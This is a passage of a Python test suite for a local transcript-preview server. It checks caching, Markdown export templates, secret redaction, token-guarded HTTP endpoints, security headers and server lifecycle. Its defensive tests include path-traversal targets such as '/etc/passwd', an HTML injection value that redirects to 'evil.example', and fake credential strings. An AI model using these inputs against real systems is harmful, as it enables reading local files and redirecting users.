                    "INSERT INTO session_message VALUES ('ses_v2nodir', 1, 'user', ?, ?)",
                    (json.dumps({"parts": [{"type": "text", "text": "Ask v2"}]}), now + 21),
                )
                conn.execute(
                    "INSERT INTO session_message VALUES ('ses_v2nodir', 2, 'assistant', ?, ?)",
                    (json.dumps({"parts": [{"type": "text", "text": "Ans v2"}]}), now + 22),
                )
                conn.commit()
            finally:
                conn.close()

            real_connect = sqlite3.connect
            part_selects = []

            def tracing_connect(*args, **kwargs):
                c = real_connect(*args, **kwargs)
                c.set_trace_callback(lambda sql: part_selects.append(sql) if "FROM part" in sql else None)
                return c

            with mock.patch.dict(os.environ, _clean_env(XDG_DATA_HOME=str(xdg)), clear=True):
                # Verify v1 parts are batch-loaded (1 query, not N=12 queries per message).
                with mock.patch.object(server.sqlite3, "connect", side_effect=tracing_connect):
                    turns1, title1, _ = server._load_session("opencode", "ses_v1test")
                self.assertEqual(len(part_selects), 1)
                self.assertEqual(title1, "V1 Title")
                self.assertEqual(len(turns1), 6)

                # Both v1 and v2 (missing directory column) must appear in discovery.
                discovered = {it["sid"] for it in server._discover_recent_sessions()}
                self.assertTrue({"ses_v1test", "ses_v2nodir"}.issubset(discovered))

                # WAL write must invalidate cached session content.
                wconn = sqlite3.connect(str(db_path))
                try:
                    wconn.execute("PRAGMA journal_mode=WAL")
                    wconn.execute(
                        "UPDATE part SET data = ? WHERE id = 'p2'",
                        (json.dumps({"type": "text", "text": "edited reply"}),),
                    )
                    wconn.commit()
                    turns_after, _, _ = server._load_session("opencode", "ses_v1test")
                finally:
                    wconn.close()
                self.assertEqual(turns_after[0]["replies"], ["edited reply"])

    def test_quick_title_skips_malformed_and_non_object_json(self):
        with tempfile.TemporaryDirectory() as td:
            fp = Path(td) / "weird.jsonl"
            fp.write_text(
                "[]\n"
                "{not-json\n"
                + json.dumps({"type": "user", "message": ["bad"]}) + "\n"
                + json.dumps({"type": "user", "message": {"content": "Real prompt"}}) + "\n",
                encoding="utf-8",
            )
            self.assertEqual(server._quick_title("claude", str(fp), "fallback"), "Real prompt")

    def test_session_cache_mtime_and_size_invalidation(self):
        _fresh_caches(self)
        with tempfile.TemporaryDirectory() as td:
            fp = Path(td) / "projects" / "demo" / "s1.jsonl"
            base_line = lambda text: (
                json.dumps({"type": "user", "timestamp": "2026-12-25T10:00:00Z", "message": {"role": "user", "content": text}}) + "\n"
            )
            _write_jsonl(fp, [{"type": "user", "timestamp": "2026-12-25T10:00:00Z", "message": {"role": "user", "content": "AAA"}}])
            orig_ns = fp.stat().st_mtime_ns

            with mock.patch.dict(os.environ, _clean_env(CLAUDE_CONFIG_DIR=td), clear=True):
                with mock.patch.object(server, "_parse_claude_with_meta", wraps=server._parse_claude_with_meta) as spy:
                    t1, _, _ = server._load_session("claude", str(fp))
                    t2, _, _ = server._load_session("claude", str(fp))
                    self.assertEqual(t1[0]["prompt"], "AAA")
                    self.assertEqual(t2[0]["prompt"], "AAA")
                    self.assertEqual(spy.call_count, 1)

                    # Same size, newer mtime -> invalidates cache.
                    fp.write_text(base_line("BBB"), encoding="utf-8")
                    os.utime(fp, ns=(orig_ns, orig_ns + 1_000_000))
                    t3, _, _ = server._load_session("claude", str(fp))
                    self.assertEqual(t3[0]["prompt"], "BBB")
                    self.assertEqual(spy.call_count, 2)

                    # Same mtime as step 2, different size -> invalidates cache.
                    cur_ns = fp.stat().st_mtime_ns
                    fp.write_text(base_line("BBB") + base_line("Two"), encoding="utf-8")
                    os.utime(fp, ns=(cur_ns, cur_ns))
                    t4, _, _ = server._load_session("claude", str(fp))
                    self.assertEqual([t["prompt"] for t in t4], ["BBB", "Two"])
                    self.assertEqual(spy.call_count, 3)

    def test_colgroup_cleanup_and_pandoc_failure_not_cached(self):
        _fresh_caches(self)
        raw_table = (
            '<table><colgroup><col style="width: 30%" /><col style="width: 70%" /></colgroup>'
            '<thead><tr><th style="width: 30%; text-align: left;">Col A</th><th>Col B</th></tr></thead>'
            "<tbody><tr><td>one</td><td>two</td></tr></tbody></table>"
        )
        # First call fails -> fallback <pre>, NOT cached.
        # Second call succeeds -> returns cleaned table without <colgroup>.
        side_effects = [
            subprocess.CompletedProcess([], 1, stdout=b"", stderr=b"boom"),
            subprocess.CompletedProcess([], 0, stdout=raw_table.encode("utf-8"), stderr=b""),
        ]
        with mock.patch.object(server.subprocess, "run", side_effect=side_effects) as m_run:
            first = server._render_markdown("| Col A | Col B |")
            second = server._render_markdown("| Col A | Col B |")
            third = server._render_markdown("| Col A | Col B |")
        self.assertEqual(m_run.call_count, 2)
        self.assertIn("<pre>", first)
        self.assertIn("<table", second)
        self.assertNotIn("<colgroup", second)
        self.assertIn("Col A", second)
        self.assertIn("one", second)
        self.assertEqual(second, third)


class TestMarkdownTemplates(unittest.TestCase):
    def _sample_session(self, *, title_explicit: bool = True):
        turns = [
            {
                "prompt": "First turn request",
                "timestamp": "12-25 10:00",
                "thinking": ["Inspect login.py first"],
                "tools": [
                    server._make_tool_call(
                        "edit_file",
                        {"Path": "src/login.py", "Target": "secure = False\n", "Replacement": "secure = True\n"},
                        output="Updated ```snippet```",
                        is_error=False,
                    ),
                    server._make_tool_call(
                        "run_command",
                        {"CommandLine": "pytest tests/test_auth.py"},
                        output="FAILED 1 test",
                        is_error=True,
                    ),
                ],
                "replies": ["Enabled `secure = True` in `src/login.py`."],
            },
            {
                "prompt": "Second turn middle question",
                "timestamp": "12-25 10:02",
                "thinking": [],
                "tools": [],
                "replies": ["Middle answer."],
            },
            {
                "prompt": "Third turn final summary",
                "timestamp": "12-25 10:05",
                "thinking": [],
                "tools": [],
                "replies": ["Summary ready."],
            },
        ]
        raw_meta = {
            "session_id": "22222222-2222-2222-2222-222222222222",
            "model": "claude-sonnet-5-6",
            "cwd": "/Users/me/work/demo",
            "git_branch": "main",
            "started_at": "2026-12-25T10:00:00Z",
            "ended_at": "2026-12-25T10:05:00Z",
            "mtime": 1798190000.0,
        }
        if title_explicit:
            raw_meta["title"] = "Fix auth bug"
        meta = server._finalize_meta(
            "claude",
            "/Users/me/.claude/projects/demo/22222222-2222-2222-2222-222222222222.jsonl",
            turns,
            raw_meta,
        )
        return turns, meta

    def test_tool_classification_exact_map_beats_substrings(self):
        for tool, expected in (
            ("search_web", "web"),
            ("web_search", "web"),
            ("websearch", "web"),
            ("read_url_content", "web"),
            ("grep_search", "search"),
            ("read_file", "read"),
        ):
            with self.subTest(tool=tool):
                self.assertEqual(md_template.classify_tool(tool), expected)

    def test_all_four_templates_toc_threshold_and_dynamic_fences(self):
        turns, meta = self._sample_session()
        expectations = {
            "standard": (
                ['schema: "rex-session-md/v1"', "## Contents", "[Turn 1](#turn-1)", "--- a/src/login.py"],
                [],
            ),
            "clean": (
                ["First turn request", "Summary ready."],
                ["<details>", "Inspect login.py first", "pytest tests/test_auth.py"],
            ),
            "obsidian": (
                ['- "agent/claude"', "> [!info] Session Info", "> [!abstract]- Thinking", "> [!example]- Tool [edit]:", "> [!failure]- Tool [shell]:"],
                [],
            ),
            "handoff": (
                ['schema: "rex-session-handoff/v1"', "## Session Snapshot", "## Files Touched", "- `src/login.py`", "## Latest Exchange (Turn 3)", "Summary ready."],
                [],
            ),
        }
        for tmpl, (required, forbidden) in expectations.items():
            with self.subTest(template=tmpl):
                md, _ = md_template.render_session_markdown(turns, meta, template=tmpl, scope="all")
                for needle in required:
                    self.assertIn(needle, md)
                for needle in forbidden:
                    self.assertNotIn(needle, md)

        # Standard TOC appears at 3 turns, omitted at 2 turns.
        std2, _ = md_template.render_session_markdown(turns[:2], meta, template="standard", scope="all")
        self.assertNotIn("## Contents", std2)

        # Dynamic fence length strictly exceeds longest internal backtick run.
        block = md_template.fenced_block("a ``` b ```` c", "md")
        lines = block.splitlines()
        self.assertEqual(lines[0], "`````md")
        self.assertEqual(lines[-1], "`````")

    def test_single_turn_auto_title_and_scope_do_not_leak_turn_one(self):
        turns, meta = self._sample_session(title_explicit=False)
        self.assertFalse(meta["title_explicit"])
        for tmpl in md_template.TEMPLATE_IDS:
            with self.subTest(template=tmpl):
                md, _ = md_template.render_session_markdown(
                    turns, meta, template=tmpl, scope="one", turn_index=2, include_tools=False
                )
                self.assertNotIn("First turn request", md)
                self.assertNotIn("Third turn final summary", md)
                self.assertNotIn("src/login.py", md)
                self.assertIn("Second turn middle question", md)
                self.assertIn("Middle answer.", md)
        fname = md_template.export_filename(meta, "handoff", turns=turns, scope="one", turn_index=2)
        self.assertNotIn("first-turn", fname)
        self.assertIn("second-turn-middle-question", fname)

    def test_secret_redaction_exact_and_idempotent(self):
        ant_tok = "sk" + "-ant-api03-abcdefghijklmnopqrstuvwx"
        aws_secret = "wJalrXUtn" + "FEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
        stripe_tok = "sk" + "_live_1234567890abcdefghijklmnop"
        hf_tok = "hf" + "_abcdefghijklmnopqrstuvwxyz1234"
        npm_tok = "npm" + "_abcdefghijklmnopqrstuvwxyz1234"
        asia_tok = "AS" + "IA1234567890ABCDEF"
        sample = (
            "Authorization: Bearer abcdefghijklmnopqrstuvwx123456\n"
            "Authorization: Basic dXNlcjpzZWNyZXRwYXNz\n"
            f"token = {ant_tok}\n"
            "API_KEY=my_very_secret_key_value_999\n"
            '"password": "hunter2_secret_value"\n'
            '"api_key":"json_secret_value_12345"\n'
            f"AWS_SECRET_ACCESS_KEY={aws_secret}\n"
            "postgres://dbuser:supersecretpass@db.example/app\n"
            f"{stripe_tok}\n"
            f"{hf_tok}\n"
            f"{npm_tok}\n"
            f"{asia_tok}\n"
            "token: standalone_secret_token_9876\n"
            "max_tokens: 123456789012\n"
            "approx_tokens: 500000000000\n"
            "token: true\n"
            "API_KEY=[REDACTED]\n"
            "normal text: hello world"
        )
        redacted, count = md_template.redact_secrets(sample)
        self.assertEqual(count, 13)
        for secret in (ant_tok, "hunter2_secret_value", "json_secret_value_12345", aws_secret, stripe_tok, hf_tok, npm_tok, asia_tok, "standalone_secret_token_9876"):
            self.assertNotIn(secret, redacted)
        for preserved in ("Bearer [REDACTED]", "Basic [REDACTED]", "postgres://dbuser:[REDACTED]@db.example/app", "max_tokens: 123456789012", "approx_tokens: 500000000000", "token: true", "API_KEY=[REDACTED]", "normal text: hello world"):
            self.assertIn(preserved, redacted)

        # Redacting already-redacted output must be a no-op with count == 0.
        second, count2 = md_template.redact_secrets(redacted)
        self.assertEqual(second, redacted)
        self.assertEqual(count2, 0)

    def test_export_filename_variants(self):
        cases = [
            ("special_chars", {"started_at": "2026-12-25T10:00:00Z", "title": "../Fix / auth: bug?", "session_id": "abcdef1234567890"}, "obsidian", "2026-12-25-fix-auth-bug-34567890-obsidian.md"),
            ("chinese_title", {"started_at": "2026-12-25T10:00:00Z", "title": "修复登录问题", "session_id": "12345678"}, "standard", "2026-12-25-修复登录问题-12345678.md"),
            ("empty_title", {"started_at": "2026-12-25T10:00:00Z", "title": "   ", "agent": "codex", "session_id": ""}, "clean", "2026-12-25-session-clean.md"),
            ("missing_time", {"title": "No time", "mtime": 0}, "standard", "no-time.md"),
        ]
        for label, meta, tmpl, suffix in cases:
            with self.subTest(case=label):
                fname = md_template.export_filename(meta, template=tmpl)
                self.assertNotIn("/", fname)
                self.assertNotIn("..", fname)
                if label == "missing_time":
                    self.assertTrue(re.match(r"^\d{4}-\d{2}-\d{2}-" + re.escape(suffix) + r"$", fname), fname)
                else:
                    self.assertEqual(fname, suffix)


class TestSecurityAndHttp(unittest.TestCase):
    def test_whitelist_valid_and_invalid_targets(self):
        with tempfile.TemporaryDirectory() as td:
            home = Path(td)
            claude_ok = home / ".claude" / "projects" / "demo" / "s.jsonl"
            codex_ok = home / ".codex" / "sessions" / "2026" / "12" / "25" / "rollout-1.jsonl"
            pi_ok = home / ".pi" / "agent" / "sessions" / "demo" / "s.jsonl"
            agy_ok = home / ".gemini" / "antigravity-cli" / "brain" / "s" / "transcript.jsonl"
            for p in (claude_ok, codex_ok, pi_ok, agy_ok):
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text("", encoding="utf-8")
            with mock.patch.object(server, "HOME", home), mock.patch.dict(os.environ, _clean_env(), clear=True):
                for agent, path in (("agy", agy_ok), ("claude", claude_ok), ("codex", codex_ok), ("pi", pi_ok)):
                    with self.subTest(valid=agent):
                        self.assertTrue(server._is_allowed_target(agent, str(path)))
                self.assertTrue(server._is_allowed_target("opencode", "ses_valid123"))
                for agent, bad in (
                    ("agy", "/etc/passwd"),
                    ("claude", str(home / "evil.jsonl")),
                    ("codex", str(codex_ok.with_suffix(".txt"))),
                    ("pi", str(home / "outside.jsonl")),
                    ("opencode", "../bad"),
                ):
                    with self.subTest(invalid=agent):
                        self.assertFalse(server._is_allowed_target(agent, bad))

    def test_http_token_and_forwarded_host(self):
        token = "test-token-1234567890"
        with _http_server(server._make_handler(token)) as (_, port):
            self.assertEqual(_http_expect_error(f"http://127.0.0.1:{port}/api/health?token=wrong"), 403)
            self.assertEqual(_http_expect_error(f"http://127.0.0.1:{port}/api/health?token=%C3%A9"), 403)
            status, _, body = _http_get(
                f"http://127.0.0.1:{port}/api/health?token={token}",
                headers={"Host": "localhost:54321"},
            )
            self.assertEqual(status, 200)
            self.assertEqual(json.loads(body), {"ok": True})

    def test_http_export_md_headers_and_redaction(self):
        _fresh_caches(self)
        with tempfile.TemporaryDirectory() as td:
            fp = _make_claude_fixture(Path(td), include_secret=True)
            token = "export-token-0123456789"
            q_target = urllib.parse.quote(str(fp))
            with mock.patch.dict(os.environ, _clean_env(CLAUDE_CONFIG_DIR=td), clear=True):
                with _http_server(server._make_handler(token)) as (_, port):
                    for bad_path in (
                        f"/api/export.md?token={token}&agent=claude&target=/etc/passwd",
                        f"/api/state?token={token}&agent=claude&target=/etc/passwd",
                        f"/view?token={token}&agent=claude&target=/etc/passwd",
                    ):
                        self.assertEqual(_http_expect_error(f"http://127.0.0.1:{port}{bad_path}"), 403)

                    _, _, raw_json = _http_get(
                        f"http://127.0.0.1:{port}/api/export.md?token={token}"
                        f"&agent=claude&target={q_target}&template=obsidian&scope=all&format=json"
                    )
                    data = json.loads(raw_json)
                    self.assertEqual(data["template"], "obsidian")
                    self.assertEqual(data["secrets_found"], 1)
                    self.assertFalse(data["redacted"])
                    self.assertIn("> [!abstract]- Thinking", data["markdown"])
                    self.assertTrue(data["filename"].endswith("-obsidian.md"))

                    # Single-turn export uses Turn 2 prompt as title instead of leaking Turn 1.
                    _, _, one_json = _http_get(
                        f"http://127.0.0.1:{port}/api/export.md?token={token}"
                        f"&agent=claude&target={q_target}&template=handoff&scope=one&turn=2&tools=0&format=json"
                    )
                    one = json.loads(one_json)
                    self.assertNotIn("Patch config", one["markdown"])
                    self.assertIn("Second question", one["markdown"])
                    self.assertNotIn("patch-config", one["filename"])

                    _, headers, body = _http_get(
                        f"http://127.0.0.1:{port}/api/export.md?token={token}"
                        f"&agent=claude&target={q_target}&template=standard&scope=all&redact=1&download=1"
                    )
                    self.assertIn("attachment;", headers.get("Content-Disposition", ""))
                    self.assertIn("[REDACTED]", body)
                    self.assertNotIn("sk-ant-1234567890", body)

    def test_http_view_ui_headers_nonce_diff_and_empty_session(self):
        _fresh_caches(self)
        with tempfile.TemporaryDirectory() as td:
            fp = _make_claude_fixture(Path(td), include_secret=True)
            empty_fp = _write_jsonl(Path(td) / "projects" / "demo" / "empty.jsonl", [])
            token = "view-token-0123456789"
            q_target = urllib.parse.quote(str(fp))
            with mock.patch.dict(os.environ, _clean_env(CLAUDE_CONFIG_DIR=td), clear=True):
                with _http_server(server._make_handler(token)) as (_, port):
                    _, headers, page = _http_get(
                        f"http://127.0.0.1:{port}/view?token={token}&agent=claude&target={q_target}&view=all"
                    )
                    self.assertEqual(headers.get("Referrer-Policy"), "no-referrer")
                    self.assertEqual(headers.get("X-Frame-Options"), "DENY")
                    csp = headers.get("Content-Security-Policy", "")
                    self.assertIn("default-src 'none'", csp)
                    self.assertIn("img-src 'self' data:;", csp)
                    nonce = re.search(r"'nonce-([^']+)'", csp).group(1)

                    dom = _DomInspector()
                    dom.feed(page)
                    self.assertTrue(dom.scripts)
                    for sc_nonce, _ in dom.scripts:
                        self.assertEqual(sc_nonce, nonce)
                    # Real rendered diff element text (cannot be fooled by CSS class name).
                    joined_diff = "\n".join(dom.diff_texts)
                    self.assertIn("-A = 1", joined_diff)
                    self.assertIn("+A = 2", joined_diff)
                    visible = "\n".join(dom.visible_text)
                    self.assertIn("claude-sonnet-5-6", visible)
                    self.assertIn("Last turn", visible)
                    self.assertIn("claude --resume 33333333-3333-3333-3333-333333333333", page)

                    # Evil view param is clamped safely.
                    evil_view = urllib.parse.quote('"><meta http-equiv=refresh content="0;url=https://evil.example">')
                    _, _, ev_page = _http_get(
                        f"http://127.0.0.1:{port}/view?token={token}&agent=claude&target={q_target}&view={evil_view}"
                    )
                    self.assertNotIn("<meta http-equiv=refresh", ev_page.lower())

                    # Empty session disables share button so UI doesn't present a dead control.
                    _, _, empty_page = _http_get(
                        f"http://127.0.0.1:{port}/view?token={token}&agent=claude&target={urllib.parse.quote(str(empty_fp))}"
                    )
                    empty_dom = _DomInspector()
                    empty_dom.feed(empty_page)
                    share_btn = next(attrs for tag, attrs in empty_dom.tags if tag == "button" and attrs.get("id") == "btn-copy-md")
                    self.assertIn("disabled", share_btn)

        bm_pos = server.PAGE_CSS.find('"Berkeley Mono"')
        mm_pos = server.PAGE_CSS.find('"Maple Mono NF CN"')
        self.assertGreaterEqual(bm_pos, 0)
        self.assertGreater(mm_pos, bm_pos)

    def test_http_lang_query_and_cookie_persistence(self):
        _fresh_caches(self)
        with tempfile.TemporaryDirectory() as td:
            fp = _make_claude_fixture(Path(td))
            token = "lang-token-0123456789"
            q_target = urllib.parse.quote(str(fp))
            with mock.patch.dict(os.environ, _clean_env(CLAUDE_CONFIG_DIR=td), clear=True):
                with _http_server(server._make_handler(token)) as (_, port):
                    url = f"http://127.0.0.1:{port}/view?token={token}&agent=claude&target={q_target}&view=all"
                    _, headers, page_zh = _http_get(url + "&lang=zh-CN")
                    set_cookie = headers.get("Set-Cookie", "")
                    self.assertIn('<html lang="zh-CN">', page_zh)
                    self.assertIn("单轮", page_zh)
                    self.assertIn("最后一轮", page_zh)
                    self.assertIn("rex_md_preview_lang=zh-CN", set_cookie)
                    self.assertIn("Max-Age=31536000", set_cookie)

                    _, _, page_ck = _http_get(url, headers={"Cookie": "rex_md_preview_lang=zh-CN"})
                    self.assertIn('<html lang="zh-CN">', page_ck)

    def test_http_view_auto_executes_early_script(self):
        _fresh_caches(self)
        with tempfile.TemporaryDirectory() as td:
            fp = _make_claude_fixture(Path(td))
            token = "auto-token-0123456789"
            q_target = urllib.parse.quote(str(fp))
            with mock.patch.dict(os.environ, _clean_env(CLAUDE_CONFIG_DIR=td), clear=True):
                with _http_server(server._make_handler(token)) as (_, port):
                    pages = {}
                    for v in ("auto", "one", "all", "invalid"):
                        _, _, body = _http_get(
                            f"http://127.0.0.1:{port}/view?token={token}&agent=claude&target={q_target}&view={v}"
                        )
                        dom = _DomInspector()
                        dom.feed(body)
                        pages[v] = (f"http://127.0.0.1:{port}/view?token={token}&agent=claude&target={q_target}&view={v}", dom.scripts[0][1])

        harness = r"""
const fs = require('fs');
const vm = require('vm');
const cases = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));
const run = (href, script, pref, throws) => {
  const replaced = [];
  const bodyCls = new Set();
  const ctx = {
    location: { href, replace: (u) => replaced.push(u) },
    URL,
    document: { body: { classList: { add: (c) => bodyCls.add(c) } } },
    localStorage: {
      getItem: (k) => {
        if (throws) throw new Error('blocked');
        if (k === 'rex_md_preview_view') return pref;
        return null;
      },
    },
  };
  vm.runInNewContext(script, ctx);
  return replaced;
};
for (const [view, [href, script]] of Object.entries(cases)) {
  const rAll = run(href, script, 'all', false);
  const rOne = run(href, script, 'one', false);
  const rErr = run(href, script, 'all', true);
  if (view === 'auto') {
    if (rAll.length !== 1 || !rAll[0].includes('view=all')) throw new Error('auto+all must redirect: ' + rAll);
  } else {
    if (rAll.length !== 0) throw new Error(view + ' must not redirect: ' + rAll);
  }
  if (rOne.length !== 0 || rErr.length !== 0) throw new Error('unexpected redirect for ' + view);
}
"""
        _run_node(self, harness, extra_js=json.dumps(pages))

    def test_cli_export_validation_and_redaction(self):
        with tempfile.TemporaryDirectory() as td:
            fp = _make_claude_fixture(Path(td), include_secret=True)
            out_dir = Path(td) / "missing_exports"
            env = _clean_env(CLAUDE_CONFIG_DIR=td)

            # Invalid CLI inputs must exit non-zero before writing output.
            for bad_args in (
                ["--agent", "claude", "--target", str(fp), "--scope", "bad"],
                ["--agent", "claude", "--target", str(fp), "--turn", "0"],
                ["--agent", "claude", "--target", str(fp), "--scope", "all", "--turn", "2"],
                ["--agent", "unknown", "--target", str(fp)],
                ["--agent", "claude", "--target", str(Path(td) / "projects" / "demo" / "missing.jsonl")],
                ["--agent", "claude", "--target", "~/.claude/projects/demo/missing.jsonl"],
            ):
                with self.subTest(bad_args=bad_args):
                    res = subprocess.run(
                        [sys.executable, str(BIN_DIR / "open_preview.py"), "export", *bad_args],
                        stdout=subprocess.PIPE,
                        stderr=subprocess.PIPE,
                        text=True,
                        env=env,
                        timeout=10,
                    )
                    self.assertNotEqual(res.returncode, 0)

            # Export Turn 1 (which actually contains the secret) with --redact into a missing dir.
            res = subprocess.run(
                [
                    sys.executable,
                    str(BIN_DIR / "open_preview.py"),
                    "export",
                    "--agent", "claude",
                    "--target", str(fp),
                    "--template", "handoff",
                    "--turn", "1",
                    "--redact",
                    "-o", str(out_dir) + "/",
                ],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                env=env,
                timeout=10,
            )
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            written = Path(res.stdout.strip())
            self.assertEqual(written.parent, out_dir)
            content = written.read_text(encoding="utf-8")
            self.assertIn('schema: "rex-session-handoff/v1"', content)
            self.assertIn("- `cfg.py`", content)
            self.assertIn("[REDACTED]", content)
            self.assertNotIn("sk-ant-1234567890", content)


class TestContentSigs(unittest.TestCase):
    def test_content_sigs_matrix(self):
        base = [{"prompt": "q", "replies": ["a"], "thinking": [], "tools": []}]
        base_sig = server._content_sigs(base)
        cases = [
            ("unchanged", [dict(base[0])], True, True),
            ("thinking_changed", [dict(base[0], thinking=["hmm"])], True, False),
            ("tool_changed", [dict(base[0], tools=[{"name": "Bash", "status": "ok"}])], True, False),
            ("prompt_changed", [dict(base[0], prompt="q2")], False, False),
            ("reply_changed", [dict(base[0], replies=["a", "b"])], False, False),
        ]
        for label, turns, same_text, same_full in cases:
            with self.subTest(case=label):
                got = server._content_sigs(turns)
                self.assertEqual(got["textSig"] == base_sig["textSig"], same_text)
                self.assertEqual(got["fullSig"] == base_sig["fullSig"], same_full)


class TestWebStop(unittest.TestCase):
    def test_stop_requires_token_and_custom_header(self):
        token = "stop-token-0123456789"
        stop_event = threading.Event()
        runtime = {"lock": threading.Lock(), "stop_event": stop_event, "foreground": False}
        with _http_server(server._make_handler(token, runtime=runtime)) as (_, port):
            base = f"http://127.0.0.1:{port}/api/server/stop?token="
            for label, tok, headers in (
                ("missing_header", token, {}),
                ("wrong_token", "wrong", {"X-Rex-Preview": "1"}),
            ):
                with self.subTest(case=label):
                    self.assertEqual(_http_expect_error(base + tok, method="POST", headers=headers), 403)
                    self.assertFalse(stop_event.is_set())
            req = urllib.request.Request(base + token, method="POST", headers={"X-Rex-Preview": "1"})
            with urllib.request.urlopen(req, timeout=2) as resp:
                self.assertEqual(json.loads(resp.read()), {"ok": True})
            self.assertTrue(stop_event.wait(timeout=2))


class TestLifecycleManagement(unittest.TestCase):
    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.addCleanup(self._td.cleanup)
        self.state_dir = Path(self._td.name) / "state"
        self._env_patch = mock.patch.dict(os.environ, _clean_env(REX_MD_PREVIEW_STATE_DIR=str(self.state_dir)), clear=True)
        self._env_patch.start()
        self.addCleanup(self._env_patch.stop)
        self.addCleanup(self._safe_stop)

    def _safe_stop(self) -> None:
        try:
            res = open_preview._stop_server()
            if not res.get("stopped"):
                pid = res.get("pid")
                if pid:
                    os.kill(pid, signal.SIGKILL)
        except Exception:
            pass

    def _run_cli(self, *cli_args: str, env: Optional[Dict[str, str]] = None) -> Dict[str, Any]:
        res = subprocess.run(
            [sys.executable, str(BIN_DIR / "open_preview.py"), *cli_args],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            env=env or _clean_env(REX_MD_PREVIEW_STATE_DIR=str(self.state_dir)),
            timeout=10,
        )
        self.assertEqual(res.returncode, 0, msg=res.stderr)
        return json.loads(res.stdout)

    def _spawn_sleeper(self) -> subprocess.Popen:
        proc = subprocess.Popen(
            ["/bin/sleep", "30"],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )

        def _reap() -> None:
            if proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=2.0)
                except subprocess.TimeoutExpired:
                    proc.kill()
                    proc.wait(timeout=2.0)

        self.addCleanup(_reap)
        return proc

    def test_idle_timeout_auto_exits_and_cold_start_rotates_token(self):
        proc = subprocess.Popen(
            [
                sys.executable,
                str(BIN_DIR / "server.py"),
                "--idle-timeout", "0.6",
                "--state-dir", str(self.state_dir),
            ],
            stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        self.addCleanup(lambda: (proc.stdout and proc.stdout.close(), proc.stderr and proc.stderr.close()))
        self.addCleanup(lambda: proc.poll() is None and (proc.terminate(), proc.wait(timeout=2.0)))

        state_file = self.state_dir / "server.json"
        deadline = time.monotonic() + 5.0
        ready_state = None
        while time.monotonic() < deadline:
            if state_file.is_file():
                cand = json.loads(state_file.read_text(encoding="utf-8"))
                if cand.get("token") and open_preview._http_health(cand["port"], cand["token"], passive=True):
                    ready_state = cand
                    break
            time.sleep(0.05)
        self.assertIsNotNone(ready_state, "server did not become healthy before deadline")
        port, token = ready_state["port"], ready_state["token"]

        # Active requests extend lifetime past the 0.6s idle window.
        for _ in range(4):
            time.sleep(0.22)
            self.assertIsNotNone(open_preview._http_health(port, token, passive=False))
            self.assertIsNone(proc.poll())

        # Passive probes must NOT prevent auto-exit.
        exit_deadline = time.monotonic() + 3.0
        while time.monotonic() < exit_deadline and proc.poll() is None:
            open_preview._http_health(port, token, passive=True, timeout=0.3)
            time.sleep(0.15)
        self.assertEqual(proc.wait(timeout=1.0), 0)

        after = json.loads(state_file.read_text(encoding="utf-8"))
        self.assertEqual(after["port"], port)
        self.assertIsNone(after["token"])
        self.assertIsNone(after["pid"])

        # Cold start rotates token while reusing port.
        port2, token2, _ = open_preview._ensure_server(idle_timeout=30)
        self.assertEqual(port2, port)
        self.assertNotEqual(token2, token)

    def test_concurrent_ensure_server_converges_to_single_instance(self):
        barrier = threading.Barrier(5)
        results: List[Tuple[int, str, int]] = []
        errors: List[Exception] = []
        lock = threading.Lock()

        def worker() -> None:
            try:
                barrier.wait(timeout=5.0)
                port, token, health = open_preview._ensure_server(idle_timeout=30)
                with lock:
                    results.append((port, token, health["pid"]))
            except Exception as exc:
                with lock:
                    errors.append(exc)

        threads = [threading.Thread(target=worker) for _ in range(5)]
        for t in threads:
            t.start()
        deadline = time.monotonic() + 15.0
        for t in threads:
            t.join(timeout=max(0.1, deadline - time.monotonic()))
            self.assertFalse(t.is_alive(), "worker thread timed out")

        self.assertEqual(errors, [])
        self.assertEqual(len(results), 5)
        self.assertEqual(len(set(results)), 1)
        stopped = open_preview._stop_server()
        self.assertTrue(stopped["was_running"])
        self.assertFalse(open_preview._pid_alive(results[0][2]))

    def test_script_hash_mismatch_auto_restarts_and_reuses_port_token(self):
        td = Path(self._td.name)
        copies = {}
        for name in ("server.py", "md_template.py", "escape_raw_html.lua"):
            dest = td / name
            shutil.copy2(BIN_DIR / name, dest)
            copies[name] = dest

        with mock.patch.object(open_preview, "SERVER_SCRIPT", copies["server.py"]):
            self.addCleanup(self._safe_stop)
            port1, token1, prev_h = open_preview._ensure_server(idle_timeout=30)
            for name, marker in (
                ("server.py", "\n# hash bump test\n"),
                ("md_template.py", "\n# template hash bump test\n"),
                ("escape_raw_html.lua", "\n-- lua hash bump test\n"),
            ):
                with self.subTest(changed_file=name):
                    with open(copies[name], "a", encoding="utf-8") as f:
                        f.write(marker)
                    st = open_preview._server_status()
                    self.assertTrue(st["running"])
                    self.assertTrue(st["stale"])
                    port_n, token_n, h_n = open_preview._ensure_server(idle_timeout=30)
                    self.assertEqual((port_n, token_n), (port1, token1))
                    self.assertNotEqual(h_n["pid"], prev_h["pid"])
                    self.assertNotEqual(h_n["script_hash"], prev_h["script_hash"])
                    self.assertFalse(open_preview._pid_alive(prev_h["pid"]))
                    prev_h = h_n

    def test_sighup_ignored_and_cli_status_stop_restart(self):
        self.assertFalse(self._run_cli("status")["running"])
        r1 = self._run_cli("restart", "--idle-timeout", "30")
        pid1, port1 = r1["pid"], r1["port"]
        self.assertTrue(r1["restarted"])
        self.assertEqual(r1["idle_timeout"], 30.0)

        if hasattr(signal, "SIGHUP"):
            os.kill(pid1, signal.SIGHUP)
            check_until = time.monotonic() + 0.35
            while time.monotonic() < check_until:
                st = self._run_cli("status")
                self.assertTrue(st["running"])
                self.assertEqual(st["pid"], pid1)
                self.assertFalse(st["stale"])
                time.sleep(0.1)

        r2 = self._run_cli("restart", "--idle-timeout", "45")
        self.assertEqual(r2["port"], port1)
        self.assertNotEqual(r2["pid"], pid1)
        self.assertEqual(r2["idle_timeout"], 45.0)
        self.assertFalse(open_preview._pid_alive(pid1))

        sp1 = self._run_cli("stop")
        self.assertTrue(sp1["stopped"])
